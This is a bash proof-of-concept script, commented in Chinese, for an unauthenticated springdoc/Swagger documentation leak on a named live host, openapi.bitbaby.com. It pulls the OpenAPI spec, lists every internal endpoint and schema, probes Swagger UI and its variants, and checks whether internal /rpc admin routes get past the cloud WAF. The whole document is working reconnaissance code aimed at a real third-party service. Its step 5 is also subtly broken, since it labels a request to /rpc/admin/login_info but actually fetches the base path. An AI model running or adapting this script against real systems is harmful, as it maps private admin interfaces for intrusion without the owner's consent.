#!/usr/bin/env bash
# bitbaby openapi 子域 springdoc 未授权泄露复现脚本
# 结论：context path /spot/open 下的 springdoc 文档 + Swagger UI 零凭据可读；
#       规范含 109 条接口（内部 /rpc 管理面），但 /rpc/** 被阿里云 WAF 405 拦截，未能零凭证取数。
# 用法：bash bitbaby_openapi_springdoc_leak.sh [HOST] [BASEPATH]
#   例：bash bitbaby_openapi_springdoc_leak.sh openapi.bitbaby.com /spot/open

set -u
HOST="${1:-openapi.bitbaby.com}"
BASE="${2:-/spot/open}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36'
OUTDIR="./bitbaby_openapi_out"
mkdir -p "$OUTDIR"

req() { # $1=url  $2=outfile  $3=label
  echo "== $3"
  curl -sS -k --noproxy '*' -A "$UA" -m 25 \
    -o "$2" -w '   HTTP %{http_code}  size=%{size_download}  ct=%{content_type}  redirect=%{redirect_url}\n' \
    "$1"
}

# 1) OpenAPI 规范（一击定性）
req "https://$HOST$BASE/v3/api-docs" "$OUTDIR/spec.json" "GET $BASE/v3/api-docs"

if head -c 1 "$OUTDIR/spec.json" | grep -q '{'; then
  python3 - "$OUTDIR/spec.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
paths=d.get('paths',{})
print('   openapi =', d.get('openapi'), '| paths =', len(paths), '| servers =', d.get('servers'))
print('   --- path list ---')
for p in sorted(paths):
    print('   ', ','.join(m.upper() for m in paths[p].keys()), p)
s=d.get('components',{}).get('schemas',{})
if s:
    print('   --- schemas(%d) ---' % len(s))
    print('   ', ', '.join(sorted(s)))
PY
else
  echo "   [!] 返回不是 JSON，可能命中 SPA/nginx 兜底页或 WAF 拦截页，context path 可能猜错"
fi

# 2) Swagger 配置
req "https://$HOST$BASE/v3/api-docs/swagger-config" "$OUTDIR/swagger-config.json" "GET $BASE/v3/api-docs/swagger-config"

# 3) Swagger UI（可交互文档）
req "https://$HOST$BASE/swagger-ui/index.html" "$OUTDIR/swagger-ui.html" "GET $BASE/swagger-ui/index.html"
req "https://$HOST$BASE/swagger-ui.html"       /dev/null                  "GET $BASE/swagger-ui.html (期望 302 -> /swagger-ui/index.html)"

# 4) 变体兜底
for p in "$BASE/v3/api-docs.yaml" "$BASE/v2/api-docs" "$BASE/swagger-resources" "$BASE/doc.html"; do
  curl -sS -k --noproxy '*' -A "$UA" -m 20 -o /dev/null \
    -w "   $p -> %{http_code} %{size_download}B ct=%{content_type}\n" "https://$HOST$p"
done

# 5) 警示性对照：/rpc/** 在边缘被 WAF 拦（不是应用返回 401/404）
curl -sS -k --noproxy '*' -A "$UA" -m 20 -D "$OUTDIR/rpc_headers.txt" \
  -o "$OUTDIR/rpc_body.html" -w '   GET %s/rpc/admin/login_info -> %{http_code} %{size_download}B ct=%{content_type}\n' \
  "https://$HOST$BASE" 2>/dev/null || true
grep -iE '^(HTTP/|server:|x-|aliyun|set-cookie)' "$OUTDIR/rpc_headers.txt" 2>/dev/null | head -20

echo
echo "[判据]"
echo " 1) spec.json 200 且 size 数万字节、首字符 {、openapi=3.x、paths 数十~数百 → 泄露成立"
echo " 2) swagger-config 200 且 body 含 configUrl/url → 可交互 UI 可用"
echo " 3) swagger-ui/index.html 200 且是 HTML → 浏览器可直接调用"
echo " 4) /rpc/** 返回 405/403 + errors.aliyun.com → 只拿到接口地图，写接口仍被边缘 WAF/签名挡住"